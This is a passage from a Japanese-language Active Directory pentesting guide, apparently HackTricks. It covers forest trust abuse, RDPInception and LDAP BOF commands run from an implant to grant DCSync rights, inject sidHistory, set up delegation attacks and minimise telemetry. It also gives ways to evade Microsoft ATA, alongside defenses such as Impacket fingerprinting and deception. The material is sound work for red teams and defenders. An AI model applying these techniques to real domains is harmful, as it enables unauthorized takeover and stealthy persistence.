このシナリオでは、外部ドメインから**自分のドメインが信頼されている**ため、そのドメインに対して**特定されていない権限**を持ちます。**自分のドメインのどのプリンシパルが外部ドメインに対してどのアクセス権を持っているか**を調べ、それを悪用できるか試す必要があります。


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="外部フォレストドメイン---一方向outbound"></span><span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>外部フォレストドメイン - 一方向（アウトバウンド）

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

このシナリオでは、**自分のドメイン**が、**別のドメイン**のプリンシパルに対して何らかの**権限**を**信頼して委ねている**状態です。

ただし、信頼するドメインから**信頼されているドメイン**には、**予測可能な名前**を持ち、**信頼パスワードをパスワードとして使用する** **ユーザーが作成されます**。つまり、**信頼するドメインのユーザーにアクセスして、信頼されているドメインに侵入する**ことで、列挙を行い、さらに権限昇格を試みることができます。


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

信頼されているドメインを侵害するもう1つの方法は、ドメインの信頼関係と**逆方向**に作成された[**SQL 信頼リンク**](abusing-ad-mssql.md#mssql-trusted-links)を見つけることです（これはあまり一般的ではありません）。

信頼されているドメインを侵害するもう1つの方法は、信頼されているドメインの**ユーザーがアクセスできる**マシンで**RDP**経由でログインするのを待つことです。その後、攻撃者は RDP セッションのプロセスにコードを注入し、そこから**被害者の元のドメインにアクセス**できます。\
さらに、**被害者がハードドライブをマウントしていた場合**、攻撃者は**RDP セッション**のプロセスから、**ハードドライブのスタートアップフォルダー**に**バックドア**を保存できます。この手法は**RDPInception**と呼ばれます。


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>ドメイン信頼関係の悪用への対策

### <span class="translation-source-anchor" id="sid-filtering"></span>**SID フィルタリング：**

- フォレスト間の信頼関係を越えて SID 履歴属性を悪用する攻撃のリスクは、SID フィルタリングによって軽減されます。SID フィルタリングは、すべてのフォレスト間信頼関係でデフォルトで有効になっています。これは、Microsoft の見解に基づき、ドメインではなくフォレストをセキュリティ境界と見なして、フォレスト内の信頼関係は安全であるという前提に立っています。
- ただし、注意点があります。SID フィルタリングはアプリケーションやユーザーアクセスに支障をきたすことがあり、そのため一時的に無効化される場合があります。

### <span class="translation-source-anchor" id="selective-authentication"></span>**選択的認証:**

- フォレスト間の信頼関係では、選択的認証を使用することで、2つのフォレストのユーザーが自動的に認証されないようにします。代わりに、信頼先のドメインまたはフォレスト内のドメインやサーバーにユーザーがアクセスするには、明示的なアクセス許可が必要です。
- これらの対策では、書き込み可能な構成名前付けコンテキスト（NC）の悪用や、信頼アカウントへの攻撃を防げない点に注意してください。

[**ドメインの信頼関係に関する詳細情報（ired.team）。**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="オンホストインプラントからのldapベースのad悪用"></span><span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>ホスト上のインプラントによるLDAPベースのAD悪用

[LDAP BOF Collection](https://github.com/P0142/LDAP-Bof-Collection)は、bloodyAD形式のLDAPプリミティブを、ホスト上のインプラント（Adaptix C2など）内で完全に実行されるx64 Beacon Object Fileとして再実装します。オペレーターは`git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make`を使ってパックをコンパイルし、`ldap.axs`を読み込んでから、ビーコンから`ldap <subcommand>`を呼び出します。すべての通信は、現在のログオンセキュリティコンテキストを使い、署名またはシーリングを適用したLDAP（389）、あるいは証明書を自動的に信頼するLDAPS（636）を経由するため、SOCKSプロキシもディスク上の痕跡も必要ありません。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="インプラント側のldap列挙"></span><span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>インプラント側でのLDAP列挙

- `get-users`、`get-computers`、`get-groups`、`get-usergroups`、`get-groupmembers`は、短縮名やOUパスを完全なDNに解決し、対応するオブジェクトをダンプします。
- `get-object`、`get-attribute`、`get-domaininfo`は、任意の属性（セキュリティ記述子を含む）と、`rootDSE`からフォレスト／ドメインのメタデータを取得します。
- `get-uac`、`get-spn`、`get-delegation`、`get-rbcd`は、ロースト攻撃の候補、委任設定、および既存の[リソースベースの制約付き委任](resource-based-constrained-delegation.md)記述子をLDAPから直接取得します。
- `get-acl`と`get-writable --detailed`はDACLを解析し、信頼先、権限（GenericAll／WriteDACL／WriteOwner／属性への書き込み）、継承を一覧表示することで、ACLを利用した権限昇格の標的をすぐに特定できます。

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="エスカレーションと永続化のためのldap書き込みプリミティブ"></span><span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>権限昇格と永続化のためのLDAP書き込みプリミティブ

- オブジェクト作成用BOF（`add-user`、`add-computer`、`add-group`、`add-ou`）を使うと、OUへの権限がある場所に新しいプリンシパルやコンピューターアカウントを仕込めます。`add-groupmember`、`set-password`、`add-attribute`、`set-attribute`は、プロパティへの書き込み権限が見つかれば、標的を直接乗っ取ります。
- `add-ace`、`set-owner`、`add-genericall`、`add-genericwrite`、`add-dcsync`などのACL関連コマンドは、任意のADオブジェクトに対するWriteDACL／WriteOwnerを、パスワードのリセット、グループメンバーシップの制御、またはDCSyncレプリケーション権限に変換し、PowerShell／ADSIの痕跡を残しません。`remove-*`系のコマンドで、注入したACEを削除できます。

### <span class="translation-source-anchor" id="委任roastingkerberosの悪用"></span><span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>委任、ロースト攻撃、Kerberosの悪用

- `add-spn`／`set-spn`を使うと、侵害したユーザーをすぐにKerberoast攻撃の対象にできます。`add-asreproastable`（UACの切り替え）は、パスワードに触れることなく、そのユーザーをAS-REPロースト攻撃の対象にします。
- 委任マクロ（`add-delegation`、`set-delegation`、`add-constrained`、`add-unconstrained`、`add-rbcd`）は、ビーコンから`msDS-AllowedToDelegateTo`、UACフラグ、または`msDS-AllowedToActOnBehalfOfOtherIdentity`を書き換え、制約付き／非制約付き／RBCDの攻撃経路を可能にし、リモートPowerShellやRSATを不要にします。

### <span class="translation-source-anchor" id="sidhistoryの注入ouの移動攻撃対象領域の調整"></span><span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>sidHistoryの注入、OUの移動、攻撃対象領域の形成

- `add-sidhistory`は、制御下のプリンシパルのSID履歴に特権SIDを注入し（[SID履歴の注入](sid-history-injection.md)を参照）、LDAP／LDAPS経由でステルス性の高いアクセス権の継承を実現します。
- `move-object`はコンピューターやユーザーのDN/OUを変更します。これにより、攻撃者は委任された権限の対象に資産を移動させてから、`set-password`、`add-groupmember`、または`add-spn`を使用できます。移動権限と継承の確認については、[OUの移動と継承された権限](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions)を参照してください。
- 対象を厳密に限定した削除コマンド（`remove-attribute`、`remove-delegation`、`remove-rbcd`、`remove-uac`、`remove-groupmember`など）を使えば、オペレーターが認証情報や永続化の仕組みを入手した後、迅速にロールバックしてテレメトリを最小限に抑えられます。

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD → Azure、Azure → AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>一般的な防御策

[**認証情報を保護する方法について、詳しくはこちらをご覧ください。**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**認証情報を保護するための防御策**

- **ドメイン管理者の制限**：ドメイン管理者はドメイン コントローラーへのログインのみを許可し、ほかのホストでの使用を避けることが推奨されます。
- **サービスアカウントの権限**：セキュリティを維持するため、サービスをドメイン管理者（DA）権限で実行してはなりません。
- **特権の使用時間制限**：DA権限を必要とするタスクでは、その使用時間を制限してください。次の方法で実現できます。`Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **LDAPリレーの緩和策**：イベントID 2889/3074/3075を監査し、その後、DCとクライアントでLDAP署名とLDAPSチャネルバインディングを適用して、LDAPの中間者攻撃やリレー攻撃を阻止します。

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="impacketの活動におけるプロトコルレベルのフィンガープリンティング"></span><span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Impacketの活動をプロトコルレベルでフィンガープリントする

一般的なADの攻撃手法を検出する場合、名前を変更したバイナリ、サービス名、一時バッチファイル、出力パスなど、**オペレーターが変更できる痕跡だけに頼らないでください**。正規のWindowsクライアントが[Kerberos](kerberos-authentication.md)、[NTLM](../ntlm/README.md)、SMB、LDAP、DCE/RPC、WMIのトラフィックをどのように生成するかをベースライン化し、オペレーターが`psexec.py`を編集した後も残る**実装上の癖**を探します。`wmiexec.py`、`dcomexec.py`、`atexec.py`、または`ntlmrelayx.py`。<sup>[[8]](#references)</sup>

- **単独でも高い確度で判定できる候補**（自組織のベースラインと照合して検証したうえで）：
  - `auth_context_id = 79231 + ctx_id`を使用する認証済みDCE/RPC
  - 認証パディングが`0xff`で埋められたDCE/RPC
  - Kerberosの`AP-REQ`をSPNEGOの`mechToken`に直接配置するLDAP Kerberosバインド
  - ASCII文字列のように見える`ClientGuid`値を含むSMB2/3ネゴシエーション要求
  - 標準外の名前空間`//./root/cimv2`を使用するWMIの`IWbemLevel1Login::NTLMLogin`
  - ハードコードされたKerberosノンス値
- **相関分析やスコアリングの特徴量として適したもの**：
  - Kerberosのetypeリストが疎、または重複していること、`PA-DATA`が通常と異なる、あるいは存在しないこと、TGS-REQのetypeの順序がネイティブなWindowsのものと異なること
  - バージョン情報が欠落しているNTLM Type 1メッセージ、またはホスト名がnullのType 3メッセージ
  - SPNEGOではなくDCE/RPCで直接運ばれるNTLMSSP、DCE/RPC検証トレーラーの欠落、またはSPNEGO/Kerberos OIDの不一致
  - 同じホスト／ユーザー／セッション／時間帯にこれらの特徴が複数見られる場合、単独の弱いフィールドよりもはるかに強い根拠となる
- **単独のアラートとしてではなく、補足情報として使用**:
  - 既定のファイル名、出力パス、ランダムなサービス名、一時的なバッチ名、既定のコンピューターアカウント名、ツール固有のHTTP/WebDAV/RDP/MSSQL文字列
  - これらはオペレーターが簡単に変更できるため、プロトコルを横断するクラスターが疑わしい理由を説明する用途に最適
- **運用上の注意**:
  - これらのシグナルの一部には、復号済みトラフィック、[PCAP/Zeekの解析](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md)、ETW、またはサービス側の可視性が必要
  - アラートに昇格させる前に、Samba/Linuxクライアント、アプライアンス、レガシーソフトウェアを対象に検証する
  - ベースラインへの信頼度を高めながら、検出を補足情報 -> ハンティング -> アラートへと段階的に昇格させる

### <span class="translation-source-anchor" id="deception-techniquesの実装"></span><span class="translation-source-anchor" id="implementing-deception-techniques"></span>**デセプション手法の実装**

- デセプションの実装では、期限切れにならないパスワードや「委任に対して信頼する」と設定されたアカウントなどの特徴を持つ、デコイユーザーやコンピューターといった罠を仕掛けます。詳細な手法として、特定の権限を持つユーザーを作成したり、高い権限を持つグループに追加したりします。<sup>[[2]](#references)</sup>
- 実用例として、次のようなツールを使用できます。`Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- デセプション手法の導入について詳しくは、[GitHubのDeploy-Deception](https://github.com/samratashok/Deploy-Deception)をご覧ください。

### <span class="translation-source-anchor" id="deceptionの特定"></span><span class="translation-source-anchor" id="identifying-deception"></span>**デセプションの特定**

- **ユーザーオブジェクト**: 不審な兆候には、一般的でないObjectSID、ログオン頻度の低さ、作成日、不正なパスワードの試行回数の少なさなどがあります。
- **一般的な兆候**: デコイの可能性があるオブジェクトの属性を実際のオブジェクトと比較すると、不整合が見つかることがあります。[HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster)などのツールは、こうした偽装の特定に役立ちます。

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**検出システムの回避**

- **Microsoft ATAの検出回避**:
  - **ユーザー列挙**: ATAによる検出を防ぐため、ドメインコントローラー上でのセッション列挙を避ける。
  - **チケットの偽装**: チケットの作成に**aes**キーを使用すると、NTLMへのダウングレードを回避でき、検出されにくくなります。
  - **DCSync攻撃**: ATAによる検出を避けるため、ドメインコントローラー以外から実行することが推奨されます。ドメインコントローラーから直接実行すると、アラートが発生します。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [ドメイントラスト攻撃ガイド](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Active Directoryにおけるデセプションのためのトラスト偽造](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [ドメイン管理者からエンタープライズ管理者へ](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [LDAP BOF Collection – Active Directoryの侵害に使うインメモリLDAPツールキット](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! ワードリストとしてのNTLMハッシュの武器化](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [Barbhack 2025 CTF（NetExec AD Lab）– 海賊](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – Impacketの解剖](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon: Netlogon経由でActive Directoryアカウントを乗っ取る](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft - CVE-2020-1472に関連するNetlogonセキュアチャネル接続の変更を管理する方法](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [忘れられたNull SessionとMS-RPCインターフェースを巡る旅](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [SIDフィルターはドメイン間のセキュリティ境界となるか？（パート4）- SIDフィルタリングの回避に関する調査](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [SIDフィルターはドメイン間のセキュリティ境界となるか？（パート5）- Golden GMSA信頼攻撃 - 子ドメインから親ドメインへ](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [SIDフィルターはドメイン間のセキュリティ境界となるか？（パート6）- スキーマ変更信頼攻撃 - 子ドメインから親ドメインへ](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [ESC5を使ってDAからEAへ](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [AD CSを悪用して子ドメインの管理者からエンタープライズ管理者へ5分で昇格する：続編](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [隠し玉のACE：Active Directory DACLバックドアの設計](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [NetExec pre2kモジュールのソースコード](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [Microsoft ADSchema - msDS-GroupMSAMembership属性](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf - HTB 海賊](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
